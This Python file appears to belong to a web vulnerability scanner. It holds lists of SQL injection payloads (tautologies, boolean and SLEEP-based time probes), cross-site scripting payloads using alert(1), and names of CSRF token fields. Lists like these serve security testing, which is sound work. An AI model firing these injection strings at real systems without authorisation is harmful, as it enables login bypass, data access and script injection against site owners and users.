SQLI_PAYLOADS = {
    "error_based": [
        "' OR 1=1 -- ",
        '" OR 1=1 -- ',
        "' OR 'a'='a' -- ",
    ],
    "boolean_based": [
        "' AND 1=1 -- ",
        "' AND 1=2 -- ",
    ],
    "time_based": [
        "' OR SLEEP(5) -- ",
        '" OR SLEEP(5) -- ',
    ],
}

XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '" onmouseover="alert(1)"',
    '<img src=x onerror=alert(1)>',
]

CSRF_TOKEN_HINTS = [
    "csrf",
    "token",
    "authenticity_token",
    "csrfmiddlewaretoken",
    "xsrf",
]
